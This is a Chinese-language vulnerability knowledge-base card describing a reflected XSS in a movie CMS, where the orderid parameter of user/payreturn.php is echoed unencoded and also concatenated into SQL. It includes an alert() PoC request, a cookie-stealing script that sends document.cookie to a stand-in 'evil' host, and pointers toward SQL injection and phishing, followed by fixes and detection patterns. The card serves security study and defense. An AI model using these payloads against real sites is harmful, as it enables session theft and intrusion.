---
id: web-generic-xss-moviecms-payreturn-orderid-echo-reflected
title: 电影 CMS user/payreturn.php 的 orderid 参数 echo 直出：未编码反射型 XSS（同参数继续拼 d_ddcenter 查询）
type: scenario
domain: web
path: web/generic/xss
technique: payreturn-orderid-echo-reflected-xss
tags:
- php
- xss
- reflected-xss
- unencoded-echo
- get-parameter
- web
cve: []
severity: medium
confidence: high
status: verified
created: '2026-12-16'
updated: '2026-12-16'
verification:
  verified_by: V1324
  verified_at: '2026-12-16T16:22:16+08:00'
  notes: 已对照原文与图04核对：user/payreturn.php $orderid=$_GET['orderid']; echo $orderid; 之后同参数拼 SELECT * FROM d_ddcenter where dd_order='<orderid>'；浏览器访问 ?orderid=<script>alert(/xss/)</script> 弹窗 /xss/（图04）。卡内代码引用/触发条件/PoC 与原文一致，echo 在查询之前的判断源自原文代码顺序。无版本/CVE，无 sources 字段，路径 web/generic/xss 合法，无比赛名；dedup2 判 new，候选不同 CMS/上下文；dup-scan.json 无本篇 pair。未验证点：未实机复现，未测同参数 SQLi。
url: /docs/web/generic/xss/web-generic-xss-moviecms-payreturn-orderid-echo-reflected/
draft: false
kb_aliases:
- payreturn.php orderid XSS
- orderid 反射型 XSS
- 电影CMS 反射型 XSS
- 支付回调按单号回显 XSS
---

## 一句话结论

电影 CMS 的 `user/payreturn.php` 取 `$_GET["orderid"]` 后既没有转义直接 `echo $orderid;`，又原样拼进 `SELECT * FROM d_ddcenter where dd_order='<orderid>'`；访问 `http://host/tuana/user/payreturn.php?orderid=<script>alert(/xss/)</script>` 即触发反射型 XSS（原文截图弹窗 `/xss/`），入口无需登录（普通用户支付返回页）。

## 原理

- **source → sink**：`$orderid = $_GET["orderid"]; ... echo $orderid;`——`orderid` 经过参数传入后直接 echo 到 HTML 页面主体，没有 `htmlspecialchars`/过滤；浏览器把 `<script>alert(/xss/)</script>` 当脚本执行。
- **上下文**：页面为 `text/html`，payload 位于 HTML 正文（非属性/JS 字符串），`<script>` 标签直接生效；也可用 `<img src=x onerror=alert(1)>`。
- **后续逻辑**：echo 之后脚本继续用同一参数 `$cm->query("SELECT * FROM d_ddcenter where dd_order='" . $orderid . "' order by dd_id desc")` 查订单（也有注入面）；根据订单的 `dd_vip` 与 `dd_adminid` 给管理员续期 `admin_endtime`——但 echo 在查询之前，XSS 触发不依赖订单存在（页面已输出 payload）。
- **边界**：受害者需访问构造的 URL（钓鱼链接、站内短信等）；如页面有全局 CSP/输出缓冲编码则失效，但该 CMS 原文实测无防护。

## 触发条件

- 目标电影 CMS 的 `user/payreturn.php` 可访问；
- `orderid` 参数被原样 `echo` 到 `text/html` 响应；
- 诱导受害者点击/访问构造 URL（GET 参数，可直接分享链接）。

## 利用步骤

1. 确认入口：`GET /tuana/user/payreturn.php?orderid=test` 页面回显 test；
2. 构造 payload：`?orderid=<script>alert(/xss/)</script>`（原文截图弹窗）；
3. 浏览器访问 `http://192.168.0.100/tuana/user/payreturn.php?orderid=<script>alert(/xss/)</script>` 验证弹窗；
4. 换用 `?orderid=<script>var i=new Image;i.src='http://evil/'+document.cookie</script>` 或窃取/利用用户会话、伪造支付返回页面钓鱼；
5. 同一参数拼 SQL 的另一面可按 SQLi 测试。

## PoC

```http
GET /tuana/user/payreturn.php?orderid=%3Cscript%3Ealert(/xss/)%3C/script%3E HTTP/1.1
Host: 192.168.0.100
```

原文浏览器地址栏：`http://192.168.0.100/tuana/user/payreturn.php?orderid=<script>alert(/xss/)</script>` → 弹窗显示 `/xss/`。

## 变体与关联

- **同类“GET 参数直出”反射型 XSS**：[[web-generic-xss-repair-print-ajax-check-get-param-reflect]]（工单系统 GET 参数直出）、[[web-generic-xss-otcms-multi-endpoint-reflected]]、[[web-generic-xss-kkcms-wx-api-echostr-empty-token-signature]]。
- **JS 上下文注入**（本 CMS 另一处 `admin/edituser.php` 的 POST id 输出在 script 内，需要闭合 `</script>`）：[[web-generic-xss-moviecms-admin-edituser-post-id-script-breakout]]。
- **同参数 SQL 注入**：`dd_order='<orderid>'` 拼接，可另外测试时间盲注。

## 检测与防御

- `echo htmlspecialchars($orderid, ENT_QUOTES, 'UTF-8')` 或模板自动转义；
- 输出编码前按上下文（HTML 正文/属性/JS/URL）选择编码；支付返回页尽量不直接回显单号或用 DOM `textContent`；
- 加 CSP、Cookie `HttpOnly`；
- 检测：访问日志 `orderid` 含 `<script`、`onerror`、`alert(` 等；WAF 规则拦截参数中的脚本标签。
